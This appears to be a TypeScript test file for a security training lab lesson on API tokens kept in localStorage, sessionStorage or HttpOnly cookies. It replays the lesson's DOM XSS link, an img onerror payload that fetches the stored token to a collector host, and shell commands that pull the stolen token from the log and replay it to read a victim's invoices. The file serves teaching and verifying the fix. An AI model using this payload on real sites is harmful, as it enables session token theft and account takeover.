import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, closeTraceCursors, collectorLog, demoFences, getPage, inAttacker, portalBase, postJson, presenterApi, resetA02Portal } from "./helpers.ts";

// token-in-localstorage: the app keeps its API token in localStorage (Vulnerable), sessionStorage (Naive) or an
// HttpOnly cookie (Fixed). The help page's DOM XSS is the vector in every mode (R11): Erik's bot opens the
// attacker's help link, the script reports what it finds to the collector, the stash fence keeps it, and the
// Try it console shows Erik's invoices when the stolen token is a real one. Every attack is the lesson's own fences.

const ID = "token-in-localstorage";
const LESSON = "A02/client-storage/token-in-localstorage.md";
type Mode = "vulnerable" | "naive" | "fixed";
const COOKIE = "nordvik_try_token";
const APP_COOKIE = "nordvik_app_token";
const ANNA = { username: "anna.berg", password: "midsommar-pole-7" }; // secret-scan:allow
const ERIKS = /NV-2021-0187/;
const LINK = (storage: "local" | "session") =>
  `erik-opens-help-link help#q=<img/src="x"/onerror="fetch(\`//${new URL(ORIGINS.collector).host}/c?t=\${Object.values(${storage}Storage)[0]}\`)">`;
const TAIL = "grep -F '/c?t=' ~/collector.log | tail -n 1 | cut -c1-110";
const STASH = (mode: Mode) => `grep -o 't=[^ ]*' ~/collector.log | tail -1 | cut -c3- | /opt/tools/use-cookie.py ${ID}/${mode}`;

beforeEach(resetA02Portal);
afterEach(() => closeTraceCursors());

/** Has the victim bot run the lesson's n-th victim-bot fence (Erik signs in to the app, opens the help link), for `mode`. */
async function erikOpens(mode: Mode, index: number): Promise<string[]> {
  const r = await presenterApi("/api/victim/run", { variant: ID, mode, step: 2, index });
  assert.equal(r.status, 200, r.text);
  const run = JSON.parse(r.text) as { ok: boolean; log: string[] };
  assert.equal(run.ok, true, r.text);
  return run.log;
}
/** The last `t=…` the collector logged, once the n-th one has arrived (the image request follows the run). */
async function reported(n: number): Promise<string> {
  const deadline = Date.now() + 10_000;
  for (;;) {
    const all = [...(await collectorLog()).matchAll(/ \/c\?t=(\S*)/g)].map((m) => m[1]!);
    if (all.length >= n) return all.at(-1)!;
    assert.ok(Date.now() < deadline, `the collector got ${all.length} reports, wanted ${n}`);
    await new Promise((r) => setTimeout(r, 250));
  }
}
const stash = async (mode: Mode) => {
  const r = await inAttacker([STASH(mode)]);
  assert.equal(r.code, 0, r.stderr);
};
/** The Victim pane's side: the attacker's page sets the stashed value, and the console it lands on holds it. */
async function land(mode: Mode, value: string): Promise<void> {
  const page = await fetch(`${ORIGINS.collector}/phish/use-cookie-${ID}/${mode}`, { redirect: "manual" });
  assert.equal(page.status, 303);
  assert.match(page.headers.getSetCookie()[0]!, new RegExp(`^${COOKIE}=${value}; Path=/v/${ID}/${mode}/; HttpOnly; SameSite=Lax$`));
  assert.equal(page.headers.get("location"), `${ORIGINS.portal}/v/${ID}/${mode}/api`);
  const console = await getPage(page.headers.get("location")!, `${COOKIE}=${value}`);
  assert.equal(console.status, 200);
  assert.ok(console.text.includes(`name="token"`) && console.text.includes(`>${value}</textarea>`), "the value is in the console's named field");
}
const api = (mode: Mode, path: string, headers: Record<string, string> = {}) =>
  fetch(`${portalBase(ID, mode)}/api/v2/${path}`, { headers }).then(async (r) => ({ status: r.status, text: await r.text() }));
const claimsOf = (t: string) => JSON.parse(Buffer.from(t.split(".")[1]!, "base64url").toString()) as { sub: string; role: string };

test("the lesson's fences are the ones these tests replay", async () => {
  assert.deepEqual(await demoFences(LESSON, "victim-bot"), [LINK("local"), LINK("local"), LINK("session"), LINK("session")]);
  assert.deepEqual(await demoFences(LESSON), [STASH("vulnerable"), TAIL, STASH("naive"), STASH("fixed")]);
  assert.equal((await demoFences(LESSON, "victim-bot")).length + (await demoFences(LESSON)).length + (await demoFences(LESSON, "attacker-web")).length, 11, "about 11 fences");
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), Array(3).fill(`phish/use-cookie-${ID}`));
  assert.deepEqual(await demoFences(LESSON, "victim"), []);
});

test("vulnerable: the XSS sends Erik's token from localStorage; it opens his invoices in the console", async () => {
  const log = await erikOpens("vulnerable", 0);
  assert.ok(log.some((l) => /opened help/.test(l)), log.join("\n"));
  const t = await reported(1);
  assert.match(t, /^[\w-]+\.[\w-]+\.[\w-]+$/, "a JSON Web Token");
  assert.equal(claimsOf(t).sub, "erik.lund");
  const stashed = await inAttacker([STASH("vulnerable")]);
  assert.match(stashed.stdout, new RegExp(`\\(${t.length} chars\\)`), "the stash fence prints the value's length");
  await land("vulnerable", t);
  const mine = await api("vulnerable", "invoices", { authorization: `Bearer ${t}` });
  assert.equal(mine.status, 200, mine.text);
  assert.match(mine.text, ERIKS);
});

test("naive: the localStorage link reports undefined; the sessionStorage link reports the token and opens Erik's invoices", async () => {
  await erikOpens("naive", 1);
  assert.equal(await reported(1), "undefined");
  assert.match((await inAttacker([TAIL])).stdout, /t=undefined$/m);
  await stash("naive");
  const nothing = await fetch(`${ORIGINS.collector}/phish/use-cookie-${ID}/naive`, { redirect: "manual" });
  assert.match(nothing.headers.getSetCookie()[0]!, new RegExp(`^${COOKIE}=undefined;`));
  assert.equal((await api("naive", "invoices", { authorization: "Bearer undefined" })).status, 401, "undefined opens nothing");
  await erikOpens("naive", 2);
  const t = await reported(2);
  assert.equal(claimsOf(t).sub, "erik.lund");
  await stash("naive");
  await land("naive", t);
  const mine = await api("naive", "invoices", { authorization: `Bearer ${t}` });
  assert.equal(mine.status, 200, mine.text);
  assert.match(mine.text, ERIKS);
});

test("fixed: the sessionStorage link reports undefined, the console says nothing usable, and Erik's app still works for him", async () => {
  const first = await erikOpens("fixed", 3);
  assert.equal(await reported(1), "undefined");
  assert.ok(first.some((l) => /signed in/.test(l)), first.join("\n"));
  await stash("fixed");
  await land("fixed", "undefined");
  const refused = await api("fixed", "invoices", { authorization: "Bearer undefined" });
  assert.equal(refused.status, 401);
  assert.equal(refused.text, '{"error":"invalid token"}');
});

test("fixed: Set-Cookie has HttpOnly, SameSite=Strict and the mode path; the sign-in answers no token in its body", async () => {
  const r = await fetch(`${portalBase(ID, "fixed")}/api/v2/session`, { method: "POST", headers: { "content-type": "application/json", origin: ORIGINS.portal }, body: JSON.stringify(ANNA) });
  assert.equal(r.status, 200);
  const set = r.headers.getSetCookie();
  assert.equal(set.length, 1);
  assert.match(set[0]!, new RegExp(`^${APP_COOKIE}=[\\w-]+\\.[\\w-]+\\.[\\w-]+; Max-Age=3600; Path=/v/${ID}/fixed/; Expires=[^;]+; HttpOnly; SameSite=Strict$`));
  assert.doesNotMatch(await r.text(), /eyJ/);
  const mine = await api("fixed", "invoices", { cookie: set[0]!.split(";")[0]! });
  assert.equal(mine.status, 200, "the cookie flow works for the owner");
  assert.match(mine.text, /NV-2021-0102/);
});

/** Signs Anna in through the cookie flow; the cookie pair, and the token inside it (a test may read what a page may not). */
async function cookieSignIn(): Promise<{ pair: string; token: string }> {
  const r = await postJson(`${portalBase(ID, "fixed")}/api/v2/session`, ANNA, undefined, { origin: ORIGINS.portal });
  assert.equal(r.status, 200, r.text);
  const pair = r.setCookies[0]!.split(";")[0]!;
  return { pair, token: pair.slice(APP_COOKIE.length + 1) };
}

test("fixed: the API ignores a bearer token (so the console's 401 is the cookie rule, not a bad token)", async () => {
  const { pair, token: t } = await cookieSignIn();
  assert.equal(claimsOf(t).sub, "anna.berg");
  assert.equal((await api("fixed", "invoices", { authorization: `Bearer ${t}` })).status, 401, "a genuine, unexpired token as a bearer");
  assert.equal((await api("fixed", "invoices", { cookie: pair })).status, 200, "the same token in the cookie");
  // The cookie of another mode on the same host is not this mode's.
  assert.equal((await api("vulnerable", "invoices", { cookie: pair })).status, 401);
});

test("fixed: no token endpoint, so no token ever reaches a page", async () => {
  const r = await postJson(`${portalBase(ID, "fixed")}/api/v2/token`, ANNA);
  assert.equal(r.status, 404);
  assert.doesNotMatch(r.text, /eyJ/);
  for (const mode of ["vulnerable", "naive"] as const) assert.equal((await postJson(`${portalBase(ID, mode)}/api/v2/token`, ANNA)).status, 200, `${mode} still hands out a bearer token`);
});

test("fixed: after a cookie sign-in, app, app/login and the console contain no token", async () => {
  const { pair } = await cookieSignIn();
  for (const page of ["app", "app/login", "api", "help"]) {
    const r = await getPage(`${portalBase(ID, "fixed")}/${page}`, pair);
    assert.equal(r.status, 200, page);
    assert.doesNotMatch(r.text, /eyJ/, `${page} carries no token`);
  }
});

test("the cookie sign-in exists only in Fixed, and the help page (the XSS vector) is in every mode", async () => {
  for (const mode of ["vulnerable", "naive"] as const) {
    const r = await fetch(`${portalBase(ID, mode)}/api/v2/session`, { method: "POST", headers: { "content-type": "application/json", origin: ORIGINS.portal }, body: JSON.stringify(ANNA) });
    assert.equal(r.status, 404, mode);
    assert.deepEqual(r.headers.getSetCookie(), [], mode);
  }
  for (const [mode, store] of [["vulnerable", "local"], ["naive", "session"], ["fixed", "cookie"]] as const) {
    const home = await getPage(`${portalBase(ID, mode)}/app/login`);
    assert.equal(home.status, 200);
    assert.ok(home.text.includes(`data-token-store="${store}"`), `${mode} keeps the token in ${store}`);
    const help = await getPage(`${portalBase(ID, mode)}/help`);
    assert.equal(help.status, 200);
    assert.ok(help.text.includes("/static/a02/help.js"), `${mode} has the help page's script`);
  }
});
